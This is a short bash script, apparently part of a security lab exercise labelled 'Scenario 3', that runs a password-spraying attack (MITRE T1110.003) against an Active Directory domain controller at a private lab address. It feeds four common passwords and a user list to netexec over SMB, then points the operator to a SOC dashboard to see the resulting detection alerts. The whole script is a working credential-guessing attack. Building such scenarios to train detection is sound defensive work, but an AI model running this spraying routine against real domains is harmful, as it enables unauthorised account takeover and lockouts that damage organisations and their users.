#!/bin/bash
set -e

DC_IP="172.20.20.10"
USERLIST="/workspace/attacks/userlist.txt"
SPRAY_PASSWORDS=("Summer2026!" "Winter2025!" "Welcome123!" "P@ssw0rd123!")

echo "========================================================================"
echo " [SCENARIO 3] Internal Active Directory Password Spraying"
echo " MITRE ATT&CK: T1110.003 (Password Spraying)"
echo "========================================================================"

echo "[*] Target Domain Controller: $DC_IP"
echo "[*] Userlist count: $(wc -l < $USERLIST) targets"
echo ""

for PASS in "${SPRAY_PASSWORDS[@]}"; do
    echo -e "\n[*] Spraying password: '${PASS}' across user list..."
    netexec smb $DC_IP -u $USERLIST -p "$PASS" --continue-on-success | grep -E "\[\+\]|\[\-\]" || true
    sleep 2
done

echo ""
echo "[+] Scenario 3 Complete. Check Blue SOC Dashboard (:8443) for Rapid SMB connection alerts!"
